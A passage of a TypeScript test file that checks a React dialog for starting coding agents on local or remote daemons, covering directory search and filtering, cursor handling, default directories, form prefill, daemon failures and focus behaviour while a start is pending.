      if (options.includeHidden) entries.unshift({ path: "/home/dev/.zulu", displayName: ".zulu", isProject: false });
      return { kind: "listing", path: "/home/dev", displayPath: "/home/dev", parent: "/canonical-parent-of-home", entries, truncated: false };
    });

  /**
   * Scenario (review of #1332): a deck search is in flight when the user
   * clears the filter with Escape, and it then fails. The unfiltered listing
   * is back on screen and shows no error for a search nobody is waiting for.
   */
  it("drops a search the filter was cleared under, failure included", async () => {
    let fail: (reason: Error) => void = () => undefined;
    const search = truncatedHome({ onSearch: () => new Promise((_resolve, reject) => { fail = reject; }) });
    renderDialog(fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories: search }));
    await currentPath("/home/dev");

    const filter = screen.getByTestId("new-agent-filter");
    fireEvent.change(filter, { target: { value: "zu" } });
    await waitFor(() => expect(search).toHaveBeenCalledTimes(2));
    fireEvent.keyDown(filter, { key: "Escape" });
    await act(async () => fail(new Error("daemon returned error: busy: try again")));

    expect(screen.queryByTestId("new-agent-search-error")).toBeNull();
    expect(screen.queryByTestId("new-agent-searching")).toBeNull();
    expect(rowPaths()).toContain("/home/dev/beta");
  });

  /**
   * Scenario (review of #1332): fleet snapshots keep arriving — a new runtime
   * object every 100 ms — while the user's filter waits out its debounce. The
   * search is still sent once the debounce has passed.
   */
  it("sends the search even while fleet snapshots keep re-rendering the dialog", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    try {
      const search = truncatedHome();
      const fleet = [deck(LOCAL, { deckKind: "local", listingOptions: true })];
      const { rerenderWith } = renderDialog(fakeRuntime({ fleet, listDirectories: search }));
      await currentPath("/home/dev");
      fireEvent.change(screen.getByTestId("new-agent-filter"), { target: { value: "zu" } });
      for (let tick = 0; tick < 6; tick += 1) {
        rerenderWith(fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories: search }));
        await act(async () => {
          await vi.advanceTimersByTimeAsync(100);
        });
      }
      expect(search).toHaveBeenCalledWith(LOCAL, "/home/dev", { includeSymlinks: true, filter: "zu" });
    } finally {
      vi.useRealTimers();
    }
  });

  /**
   * Scenario (review of #1332): a filter has found a directory past the cap;
   * turning Show hidden on keeps the filter, searches the deck again with
   * hidden directories included, and keeps the cursor on the found row.
   */
  it("keeps the filter and its deck search across a Show hidden toggle", async () => {
    const search = truncatedHome();
    renderDialog(fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories: search }));
    await currentPath("/home/dev");
    fireEvent.change(screen.getByTestId("new-agent-filter"), { target: { value: "zu" } });
    await waitFor(() => expect(rowPaths()).toContain("/zulu"));
    fireEvent.keyDown(directoryList(), { key: "j" });
    expect(activeRow()).toBe("/zulu");

    fireEvent.click(screen.getByTestId("new-agent-show-hidden"));
    await waitFor(() => expect(rowPaths()).toEqual(["/canonical-parent-of-home", "/home/dev/.zulu", "/zulu"]));
    expect(screen.getByTestId("new-agent-filter")).toHaveValue("zu");
    expect(search).toHaveBeenLastCalledWith(LOCAL, "/home/dev", { includeSymlinks: true, includeHidden: true, filter: "zu" });
    expect(activeRow()).toBe("/zulu");
  });

  /**
   * Scenario (review of #1332): Show hidden re-runs a deck search that is slow
   * to answer, and the user moves the cursor while it is out. When it lands
   * the cursor stays where the user put it, rather than going back to the row
   * the toggle was on.
   */
  it("does not undo a cursor move made while a Show hidden search was out", async () => {
    let release: () => void = () => undefined;
    const found = { path: "/zulu", displayName: "zulu-target", isProject: false };
    const hidden = { path: "/home/dev/.zeta", displayName: ".zeta", isProject: false };
    const answer = (entries: typeof found[]): DeckDirectoryListing => ({ kind: "listing", path: "/home/dev", displayPath: "/home/dev", parent: "/canonical-parent-of-home", entries, truncated: false });
    const search = truncatedHome({
      onSearch: (options) => (options.includeHidden ? new Promise((resolve) => { release = () => resolve(answer([hidden, found])); }) : Promise.resolve(answer([found]))),
    });
    renderDialog(fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories: search }));
    await currentPath("/home/dev");
    // `e` also matches both of HOME's own entries, so the reload leaves rows to move among.
    fireEvent.change(screen.getByTestId("new-agent-filter"), { target: { value: "e" } });
    await waitFor(() => expect(rowPaths()).toEqual(["/canonical-parent-of-home", "/zulu"]));
    fireEvent.keyDown(directoryList(), { key: "j" });
    expect(activeRow()).toBe("/zulu");

    fireEvent.click(screen.getByTestId("new-agent-show-hidden"));
    await waitFor(() => expect(search).toHaveBeenLastCalledWith(LOCAL, "/home/dev", { includeSymlinks: true, includeHidden: true, filter: "e" }));
    fireEvent.keyDown(directoryList(), { key: "k" });
    const moved = activeRow();
    expect(moved).toBe("/canonical-parent-of-home");
    await act(async () => release());
    await waitFor(() => expect(rowPaths()).toContain("/home/dev/.zeta"));
    expect(activeRow()).toBe(moved);
  });

  /**
   * Scenario (review of #1332): the Show hidden reload itself is slow, and the
   * user moves from `Alpha-project` to `beta` while it is out. When it lands —
   * with `.config` now first, so every index has shifted — the cursor is on
   * `beta`, the row the user moved to, not back on `Alpha-project`.
   */
  it("keeps the row a user moved to while a Show hidden reload was out", async () => {
    let release: () => void = () => undefined;
    const listDirectories = vi.fn(async (_deckId: string, _path?: string, options?: DeckListingOptions): Promise<DeckDirectoryListing> => {
      const home = structuredClone(TREE[""]);
      if (!options?.includeHidden || home.kind !== "listing") return home;
      const widened = { ...home, entries: [{ path: "/home/dev/.config", displayName: ".config", isProject: false }, ...home.entries] };
      return new Promise((resolve) => { release = () => resolve(widened); });
    });
    renderDialog(fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories }));
    await currentPath("/home/dev");
    expect(activeRow()).toBe("/home/dev/Alpha-project");

    fireEvent.keyDown(directoryList(), { key: "." });
    await waitFor(() => expect(listDirectories).toHaveBeenLastCalledWith(LOCAL, "/home/dev", { includeSymlinks: true, includeHidden: true }));
    fireEvent.keyDown(directoryList(), { key: "j" });
    expect(activeRow()).toBe("/home/dev/beta");
    await act(async () => release());
    await waitFor(() => expect(rowPaths()).toContain("/home/dev/.config"));
    expect(activeRow()).toBe("/home/dev/beta");
  });

  /**
   * Scenario (review of #1332): the cursor is on the third row of the
   * truncated listing when a one-match search lands. The cursor stays on a
   * row that exists, so Enter still opens something.
   */
  it("keeps the cursor on a real row when a search leaves fewer rows", async () => {
    const search = truncatedHome();
    renderDialog(fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories: search }));
    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: "j" });
    fireEvent.change(screen.getByTestId("new-agent-filter"), { target: { value: "e" } });
    fireEvent.keyDown(screen.getByTestId("new-agent-filter"), { key: "ArrowDown" });
    fireEvent.keyDown(screen.getByTestId("new-agent-filter"), { key: "ArrowDown" });
    await waitFor(() => expect(rowPaths()).toEqual(["/canonical-parent-of-home", "/zulu"]));
    expect(activeRow()).not.toBeUndefined();
  });

  /**
   * Scenario (review of #1332): a symlink leads to a sibling directory, so two
   * rows share one path. Each is its own row — no duplicate React key — and a
   * Show hidden reload keeps the cursor on the row the user was on, not on
   * the first row with that path.
   */
  it("keeps a link and the directory it leads to apart", async () => {
    const errors = vi.spyOn(console, "error").mockImplementation(() => undefined);
    try {
      const listDirectories = vi.fn(async (_deckId: string, _path?: string, options?: DeckListingOptions): Promise<DeckDirectoryListing> => ({
        kind: "listing",
        path: "/home/dev",
        displayPath: "/home/dev",
        entries: [
          ...(options?.includeHidden ? [{ path: "/home/dev/.hidden", displayName: ".hidden", isProject: false }] : []),
          { path: "/home/dev/work", displayName: "alias", isProject: false, isSymlink: true },
          { path: "/home/dev/work", displayName: "work", isProject: false },
        ],
        truncated: false,
      }));
      renderDialog(fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local", listingOptions: true })], listDirectories }));
      await currentPath("/home/dev");
      expect(within(directoryList()).getAllByRole("option")).toHaveLength(2);
      const selectedName = () => directoryList().querySelector("[aria-selected='true'] .new-agent-row-name")?.textContent;
      expect(selectedName()).toBe("alias");
      fireEvent.keyDown(directoryList(), { key: "j" });
      expect(selectedName()).toBe("work");

      // On `work`, the SECOND row with that path: a path-only match would
      // land on `alias`.
      fireEvent.keyDown(directoryList(), { key: "." });
      await waitFor(() => expect(within(directoryList()).getAllByRole("option")).toHaveLength(3));
      expect(selectedName()).toBe("work");
      expect(errors.mock.calls.some((call) => String(call[0]).includes("same key"))).toBe(false);
    } finally {
      errors.mockRestore();
    }
  });
});

describe("New agent dialog — going up (PRD #1223 U3)", () => {
  /**
   * Scenario: browse into `beta`. The browser offers Use this directory and
   * no Up button; the `..` row is what goes up, and clicking it lists the
   * reply's parent with the cursor back on `beta`. The footer carries Discard
   * (#1247) and Start and nothing else — no Back, since there is no step to go
   * back to.
   */
  it("goes up by the .. row, with no Up button anywhere", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: "j" });
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await currentPath("/home/dev/beta");

    const flow = screen.getByTestId("new-agent-dialog");
    expect(within(flow).queryByRole("button", { name: /^up$/i })).toBeNull();
    expect(within(flow.querySelector("footer")!).getAllByRole("button").map((button) => button.textContent?.trim())).toEqual(["Discard", "Create agent"]);
    expect(within(screen.getByTestId("new-agent-directory-panel")).getAllByRole("button").map((button) => button.textContent?.trim())).toEqual(["Use this directory"]);
    const up = within(directoryList()).getAllByRole("option")[0];
    expect(up).toHaveTextContent("..");
    fireEvent.click(up);
    await currentPath("/home/dev");
    expect(activeRow()).toBe("/home/dev/beta");
  });
});

describe("New agent dialog — the daemon's default directory (PRD #1223)", () => {
  /**
   * Scenario: the daemon's config names `default_dir = "/home/dev/beta"`. The
   * browser opens THERE — not in home, and without listing home first — and
   * its `..` row still walks above it, back to home and beyond.
   */
  it("opens the browser in the daemon's default directory, and .. still walks above it", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), defaultDir: "/home/dev/beta" })) });
    renderDialog(runtime);

    await currentPath("/home/dev/beta");
    expect(runtime.listDirectories).toHaveBeenCalledTimes(1);
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, "/home/dev/beta");
    expect(activeRow()).toBe("/home/dev/beta/leaf");

    const up = within(directoryList()).getAllByRole("option")[0];
    expect(up).toHaveTextContent("..");
    fireEvent.click(up);
    await currentPath("/home/dev");
    expect(activeRow()).toBe("/home/dev/beta");
  });

  /**
   * Scenario: no default directory is configured — or the daemon is older than
   * the setting and never names one. The browser opens in the daemon user's
   * home, as it always has.
   */
  it.each([
    ["no default directory is configured", DECK_OPTIONS],
    ["the daemon is older than the options query", { kind: "unsupported", desktopAgents: [] } as NewAgentOptions],
  ])("opens in home when %s", async (_case, options) => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => structuredClone(options)) });
    renderDialog(runtime);

    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledTimes(1);
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
  });

  /**
   * Scenario: the daemon named a default directory that is gone by the time it
   * is listed. The browser falls back to home rather than opening on an error.
   */
  it("falls back to home when the default directory no longer lists", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), defaultDir: "/home/dev/vanished" })) });
    renderDialog(runtime);

    await currentPath("/home/dev");
    expect(vi.mocked(runtime.listDirectories).mock.calls.map(([, path]) => path)).toEqual(["/home/dev/vanished", undefined]);
    expect(screen.queryByTestId("new-agent-directory-error")).toBeNull();
  });

  /**
   * Scenario: the options query itself fails (the daemon's query pool is busy).
   * The browser still opens, in home, so it never waits on a setting.
   */
  it("still lists home when the options query fails", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => { throw new Error("daemon returned error: busy: too many new-agent queries"); }) });
    renderDialog(runtime);

    await currentPath("/home/dev");
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
  });
});

describe("New agent dialog — form (PRD #1223 M4)", () => {
  /**
   * Scenario: reach the form against three decks' options. Command is the
   * deck's configured default command when it has one — ahead of the last
   * command — then the last command started on that daemon, then blank.
   */
  it.each([
    ["the default command", { defaultCommand: "opencode", lastCommand: "claude" }, "opencode"],
    ["the last command", { lastCommand: "claude --model haiku" }, "claude --model haiku"],
    ["blank", {}, ""],
  ])("prefills Command with %s", async (_case, patch, expected) => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), ...patch })) });
    renderDialog(runtime);
    await reachForm();

    await waitFor(() => expect(screen.getByTestId("new-agent-command")).toHaveValue(expected));
    expect(screen.getByTestId("new-agent-name")).toHaveValue("leaf");
  });

  /**
   * Scenario: reach the form and look for an Agent picker. There is none — no
   * select, no "Agent" field, no `auto` — because it saved one word of typing
   * (every default command is the agent's bare binary name), its `auto` meant
   * nothing and its label went stale against an edited Command (PRD #1223).
   * What the agent runs is the Command field, typed as the user wants it.
   */
  it("has no Agent picker: Command is what the agent runs", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await reachForm();

    expect(screen.queryByTestId("new-agent-agent")).toBeNull();
    const form = screen.getByTestId("new-agent-form");
    expect(form.querySelector("select")).toBeNull();
    expect(within(form).queryByText(/^Agent$/)).toBeNull();
    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "pi --thinking" } });
    expect(screen.getByTestId("new-agent-command")).toHaveValue("pi --thinking");
  });

  /**
   * Scenario: submit the form. The start names the daemon captured at the daemon
   * step, the directory the daemon returned, and the Name and Command as they
   * stand; a blank Command sends no command at all, which starts the daemon's
   * default shell.
   */
  it("starts on the captured deck with the form's values, and a blank Command sends none", async () => {
    const runtime = fakeRuntime({ newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(DECK_OPTIONS), lastCommand: "claude" })) });
    renderDialog(runtime);
    await reachForm();
    await waitFor(() => expect(screen.getByTestId("new-agent-command")).toHaveValue("claude"));

    fireEvent.click(screen.getByTestId("new-agent-start"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenCalledWith({ type: "start_agent", deckId: LOCAL, cwd: "/home/dev/beta/leaf", command: "claude", displayName: "leaf", runsIn: "local" });
  });

  /**
   * Scenario: the Name is typed with surrounding spaces, then blanked. The
   * start sends it trimmed, as the TUI's `resolve_display_name` trims a plain
   * agent's Name, and a whitespace-only Name sends no name at all.
   */
  it("trims the Name of a plain agent, as the TUI does, and sends none when it is blank", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await reachForm();
    await waitFor(() => expect(runtime.newAgentOptions).toHaveBeenCalled());

    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "  reviewer  " } });
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenLastCalledWith(expect.objectContaining({ type: "start_agent", displayName: "reviewer" }));

    const blank = fakeRuntime();
    cleanupAndRender(blank);
    await reachForm();
    await waitFor(() => expect(blank.newAgentOptions).toHaveBeenCalled());
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "   " } });
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(blank.runAction).toHaveBeenCalledTimes(1));
    expect(blank.runAction).toHaveBeenCalledWith({ type: "start_agent", deckId: LOCAL, cwd: "/home/dev/beta/leaf", runsIn: "local" });
  });

  it("sends no command for a blank Command", async () => {
    const runtime = fakeRuntime();
    renderDialog(runtime);
    await reachForm();
    await waitFor(() => expect(runtime.newAgentOptions).toHaveBeenCalled());

    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "   " } });
    fireEvent.submit(screen.getByTestId("new-agent-form"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenCalledWith({ type: "start_agent", deckId: LOCAL, cwd: "/home/dev/beta/leaf", displayName: "leaf", runsIn: "local" });
  });

  /**
   * Scenario: the daemon refuses the start. The dialog stays open on the form
   * with the refusal inline, the Name and Command exactly as entered, Start
   * available again — and the runtime's global copy of the error is dropped.
   */
  it("keeps the dialog open with an inline error and the values entered", async () => {
    const runtime = fakeRuntime({ runAction: vi.fn(async () => { throw new Error("daemon returned error: invalid-path: cwd must be absolute"); }) });
    const { onClose } = renderDialog(runtime);
    await reachForm();
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "my-name" } });
    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "claude --model haiku" } });

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-error")).toHaveTextContent("invalid-path: cwd must be absolute");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("my-name");
    expect(screen.getByTestId("new-agent-command")).toHaveValue("claude --model haiku");
    expect(screen.getByTestId("new-agent-start")).toBeEnabled();
    expect(runtime.clearError).toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
  });
});

describe("New agent dialog — a daemon that leaves mid-flow (PRD #1223 M4)", () => {
  const GONE = `that daemon is not one this app is observing: ${LOCAL}`;

  /**
   * Scenario: the chosen deck leaves the fleet before its home is listed. The
   * refusal is shown at the daemon field, focus goes back there, nothing is
   * chosen in its place, and no other deck is asked for anything.
   */
  it("clears the flow back to the daemon field when the listing is refused for a departed deck", async () => {
    const runtime = fakeRuntime({ listDirectories: vi.fn(async (): Promise<DeckDirectoryListing> => { throw new Error(GONE); }) });
    renderDialog(runtime);

    expect(await screen.findByTestId("new-agent-deck-notice")).toHaveTextContent("that daemon is not one this app is observing");
    await waitFor(() => expect(deckList()).toHaveFocus());
    expect(deckList().querySelector("[data-chosen='true']")).toBeNull();
    expect(screen.queryByTestId("new-agent-chosen-deck")).toBeNull();
    expect(screen.getByTestId("new-agent-directory-idle")).toBeVisible();
    expect(runtime.listDirectories).toHaveBeenCalledTimes(1);
    expect(runtime.listDirectories).toHaveBeenCalledWith(LOCAL, undefined);
  });

  /**
   * Scenario: the chosen deck leaves between choosing a directory and the
   * start. The start's refusal clears the directory panel and the form — no
   * listing, no chosen directory, a blank Name — refocuses the daemon field and
   * shows the refusal there. It is the wizard's return to its deck step, with
   * no navigation.
   */
  it("clears the directory panel and the form when the start is refused for a departed deck", async () => {
    const runtime = fakeRuntime({ runAction: vi.fn(async () => { throw new Error(GONE); }) });
    renderDialog(runtime);
    await reachForm();
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "typed" } });

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-deck-notice")).toHaveTextContent("that daemon is not one this app is observing");
    await waitFor(() => expect(deckList()).toHaveFocus());
    expect(screen.queryByTestId("new-agent-directory-list")).toBeNull();
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("No directory chosen yet");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("");
    expect(screen.getByTestId("new-agent-name")).toBeDisabled();
    expect(screen.queryByTestId("new-agent-error")).toBeNull();
    expect(runtime.runAction).toHaveBeenCalledTimes(1);

    // Choosing the daemon again starts over on it.
    fireEvent.keyDown(deckList(), { key: "Enter" });
    await currentPath("/home/dev");
    expect(screen.queryByTestId("new-agent-deck-notice")).toBeNull();
  });
});

describe("New agent dialog — older decks (PRD #1223 M5)", () => {
  /**
   * Scenario (PRD #1223 U1, PR #1451 round 3): a connected deck that does not
   * advertise the listing verb carries the crate's `newAgentReason`, so it
   * cannot take a spawn. It is not listed — nor is its reason shown — and is
   * not chosen even when the flow was opened from it: the one eligible deck
   * is, and the keys only move among listed decks.
   */
  it("leaves a daemon without the listing verb out of the daemon field", async () => {
    const reason = "This deck does not advertise list-directories, so it cannot be browsed for a directory to start in. Create agents on it from the TUI on its host, or upgrade the daemon.";
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE, { newAgentReason: reason })] });
    renderDialog(runtime, { initialDeckId: REMOTE });

    const options = within(deckList()).getAllByRole("option");
    expect(options.map((option) => option.getAttribute("data-deck-id"))).toEqual([LOCAL]);
    expect(screen.getByTestId("new-agent-dialog")).not.toHaveTextContent("list-directories");
    fireEvent.keyDown(deckList(), { key: "j" });
    fireEvent.keyDown(deckList(), { key: "Enter" });
    // The local deck, the only eligible one, is what the field chose on open.
    // Awaited: the first listing follows the options answer (PRD #1223's
    // `defaultDir`), so it lands a microtask after the choice.
    await waitFor(() => expect(vi.mocked(runtime.listDirectories).mock.calls.map(([deckId]) => deckId)).toEqual([LOCAL]));
    expect(deckList().querySelector("[data-chosen='true']")).toHaveAttribute("data-deck-id", LOCAL);
  });

  /**
   * Scenario: a daemon that answers the listing `unsupported` anyway — replaced
   * by an older build between its handshake and the request — says it cannot be
   * browsed, offers no way to type a path, and puts focus back on the daemon
   * field, since another deck is the one thing left to do. There is no Back.
   */
  it("points back at the daemon field when a daemon answers the listing unsupported", async () => {
    const runtime = fakeRuntime({ listDirectories: vi.fn(async (): Promise<DeckDirectoryListing> => ({ kind: "unsupported" })) });
    renderDialog(runtime);

    expect(await screen.findByTestId("new-agent-no-browse")).toHaveTextContent("Choose another daemon");
    expect(screen.queryByTestId("new-agent-directory-list")).toBeNull();
    expect(screen.queryByTestId("new-agent-path")).toBeNull();
    expect(screen.queryByTestId("new-agent-directory-back")).toBeNull();
    await waitFor(() => expect(deckList()).toHaveFocus());
    expect(screen.getByTestId("new-agent-start")).toBeDisabled();
    expect(runtime.runAction).not.toHaveBeenCalled();
  });

  /**
   * Scenario: the daemon has no options query. Command is prefilled from this
   * app's memory of the daemon's last command. (The fallback registry is still
   * this app's own, for voice's "use codex"; there is no picker to label.)
   */
  it("falls back to this app's memory and registry on a daemon without the options query", async () => {
    const runtime = fakeRuntime({
      newAgentOptions: vi.fn(async (): Promise<NewAgentOptions> => ({ kind: "unsupported", desktopAgents: [{ id: "codex", displayName: "Codex", defaultCommand: "codex" }], lastCommand: "codex --model gpt-5.6-sol" })),
    });
    renderDialog(runtime);
    await reachForm();

    await waitFor(() => expect(screen.getByTestId("new-agent-command")).toHaveValue("codex --model gpt-5.6-sol"));
    expect(screen.queryByTestId("new-agent-desktop-registry")).toBeNull();
    expect(screen.queryByText(/this app's own/)).toBeNull();
  });
});

describe("New agent dialog — after the start (PRD #1223 M5)", () => {
  /**
   * Scenario: the daemon accepts the start and returns agent `7`. The other deck
   * already runs an agent `7`, and the target deck does not list its own yet —
   * so nothing opens and the dialog says it is waiting. When the target deck's
   * fleet entry lists `7`, the pane is asked for exactly once, by the
   * composite identity.
   */
  it("opens the pane only once the target deck lists the agent", async () => {
    const runtime = fakeRuntime({ fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE, {}, [createFixtureStartedAgent({ id: "7", daemonId: REMOTE })])] });
    const { onAppeared, rerenderWith } = renderDialog(runtime, { initialDeckId: LOCAL });
    await reachForm();

    fireEvent.click(screen.getByTestId("new-agent-start"));
    expect(await screen.findByTestId("new-agent-waiting")).toBeVisible();
    expect(onAppeared).not.toHaveBeenCalled();

    rerenderWith({ ...runtime, fleet: [deck(LOCAL, { deckKind: "local" }, [createFixtureStartedAgent({ id: "7", daemonId: LOCAL })]), runtime.fleet[1]] });

    await waitFor(() => expect(onAppeared).toHaveBeenCalledTimes(1));
    expect(onAppeared).toHaveBeenCalledWith({ deckId: LOCAL, agentId: "7" });
  });

  /**
   * Scenario: daemon process A accepts the start and returns agent `7`. Before
   * the wait sees it, the deck restarts as process B and lists an unrelated
   * agent `7`: the dialog keeps waiting and opens nothing. When the deck lists
   * A's `7` (control), the pane is asked for once, bound to process A; a start
   * that named no process must likewise wait for an unnamed row.
   */
  it.each(["process-a", undefined])("never takes a restarted deck's agent with the same id for the one it started (%s)", async (startedBy) => {
    const runtime = fakeRuntime({ runAction: vi.fn(async () => ({ ok: true, agentId: "7", agentIncarnation: startedBy })) });
    const { onAppeared, rerenderWith } = renderDialog(runtime, { initialDeckId: LOCAL });
    await reachForm();

    fireEvent.click(screen.getByTestId("new-agent-start"));
    expect(await screen.findByTestId("new-agent-waiting")).toBeVisible();

    const listing = (incarnation: string | undefined) => [deck(LOCAL, { deckKind: "local" }, [{ ...createFixtureStartedAgent({ id: "7", daemonId: LOCAL }), incarnation }]), runtime.fleet[1]];
    await act(async () => {
      rerenderWith({ ...runtime, fleet: listing("process-b") });
    });
    expect(onAppeared).not.toHaveBeenCalled();
    expect(screen.getByTestId("new-agent-waiting")).toBeVisible();

    rerenderWith({ ...runtime, fleet: listing(startedBy) });
    await waitFor(() => expect(onAppeared).toHaveBeenCalledTimes(1));
    expect(onAppeared).toHaveBeenCalledWith({ deckId: LOCAL, agentId: "7", incarnation: startedBy });
  });

  /**
   * Scenario: the daemon accepts the start and never lists the agent. Once the
   * bound passes, the flow reports the agent as started on that daemon and not
   * yet listed — and a listing that arrives afterwards opens nothing.
   */
  it("gives up after the bound and reports the agent as started but not listed", async () => {
    const runtime = fakeRuntime();
    const { onAppeared, onNotAppeared, rerenderWith } = renderDialog(runtime, { appearTimeoutMs: 30 });
    await reachForm();
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "worker" } });

    fireEvent.click(screen.getByTestId("new-agent-start"));

    await waitFor(() => expect(onNotAppeared).toHaveBeenCalledTimes(1));
    expect(onNotAppeared).toHaveBeenCalledWith({ deckName: "Local daemon", agentName: "worker" });
    await act(async () => {
      rerenderWith({ ...runtime, fleet: [deck(LOCAL, { deckKind: "local" }, [createFixtureStartedAgent({ id: "7", daemonId: LOCAL })]), runtime.fleet[1]] });
    });
    expect(onAppeared).not.toHaveBeenCalled();
  });
});

describe("New agent dialog — a start in flight (PRD #1223 audit F5)", () => {
  /** A `runAction` whose answer the test releases by hand. */
  function heldStart() {
    let settle: { resolve: (value: { ok: boolean; agentId?: string }) => void; reject: (cause: unknown) => void } | undefined;
    const runAction = vi.fn(() => new Promise<{ ok: boolean; agentId?: string }>((resolve, reject) => { settle = { resolve, reject }; }));
    return { runAction, settle: () => settle! };
  }

  /**
   * Scenario: Start is pressed and the daemon has not answered. The header's
   * close button is disabled and says why, and neither Esc nor a backdrop
   * click closes the dialog. Once the daemon refuses the start, the
   * refusal is shown and every way out works again.
   */
  it("cannot be closed until the daemon answers the start", async () => {
    const held = heldStart();
    const runtime = fakeRuntime({ runAction: held.runAction });
    const { onClose } = renderDialog(runtime);
    await reachForm();

    fireEvent.click(screen.getByTestId("new-agent-start"));
    expect(await screen.findByTestId("new-agent-starting")).toHaveTextContent("Waiting for the daemon to answer the start");
    const close = screen.getByRole("button", { name: "Close new agent" });
    expect(close).toBeDisabled();
    expect(close).toHaveAttribute("title", expect.stringContaining("Waiting for the daemon to answer the start"));
    fireEvent.click(close);
    fireEvent.keyDown(screen.getByTestId("new-agent-dialog"), { key: "Escape" });
    fireEvent.mouseDown(screen.getByTestId("new-agent-backdrop"));
    expect(onClose).not.toHaveBeenCalled();

    await act(async () => held.settle().reject(new Error("the daemon did not answer the start within 15s")));

    expect(await screen.findByTestId("new-agent-error")).toHaveTextContent("did not answer the start within 15s");
    expect(screen.queryByTestId("new-agent-starting")).toBeNull();
    expect(screen.getByRole("button", { name: "Close new agent" })).toBeEnabled();
    fireEvent.keyDown(screen.getByTestId("new-agent-dialog"), { key: "Escape" });
    fireEvent.mouseDown(screen.getByTestId("new-agent-backdrop"));
    fireEvent.click(screen.getByRole("button", { name: "Close new agent" }));
    expect(onClose).toHaveBeenCalledTimes(3);
  });

  /**
   * Scenario (Greptile's review of PR #1235): press Start and let the daemon hold
   * its answer. Every control in the dialog is disabled at once, so no tab stop
   * is left inside it and none outside either — the background is inert — and
   * the dialog itself is the focus target that is left; once the daemon refuses
   * the start, focus goes back to the Name field it was taken from. The sentence explaining
   * why nothing answers is a live region, which is the only way a screen reader
   * learns it: a disabled close button announces neither itself nor the `title` that
   * carries the same explanation for a sighted user.
   *
   * **Focus is asserted to BE the dialog, not merely inside it, and that is
   * what makes this deterministic.** jsdom 31 implements the browser's focus
   * fixup: a focused control that becomes disabled is blurred to `<body>` at
   * jsdom's next rendering tick (a 16 ms interval), not at once. "Inside the
   * dialog" therefore held or failed depending on whether that tick fell
   * before the assertion — red 7 times in 60 runs of this file under load, and
   * once in CI on PR #2294. The control that had focus here is the Name field
   * `reachForm` left it in, and it is inside the dialog until the tick and on
   * `<body>` after it, so with focus left on it this fails on either side of
   * the tick; the dialog itself stays focusable, so the fixup never moves
   * focus off it.
   */
  it("keeps focus and an announcement in the dialog while every control is disabled", async () => {
    const held = heldStart();
    const runtime = fakeRuntime({ runAction: held.runAction });
    renderDialog(runtime);
    await reachForm();

    fireEvent.click(screen.getByTestId("new-agent-start"));
    const starting = await screen.findByTestId("new-agent-starting");
    expect(starting).toHaveAttribute("role", "status");

    const flow = screen.getByTestId("new-agent-dialog");
    const focusable = Array.from(flow.querySelectorAll<HTMLElement>("button, input, select, textarea"));
    expect(focusable.length).toBeGreaterThan(0);
    expect(focusable.every((control) => control.hasAttribute("disabled"))).toBe(true);
    expect(flow).toHaveAttribute("tabindex", "-1");
    expect(document.activeElement).toBe(flow);

    await act(async () => held.settle().reject(new Error("the daemon did not answer the start within 15s")));
    await screen.findByTestId("new-agent-error");
    expect(screen.getByRole("button", { name: "Close new agent" })).toBeEnabled();
    // Back on the field the start was made from, not left on the dialog's frame.
    expect(document.activeElement).toBe(screen.getByTestId("new-agent-name"));
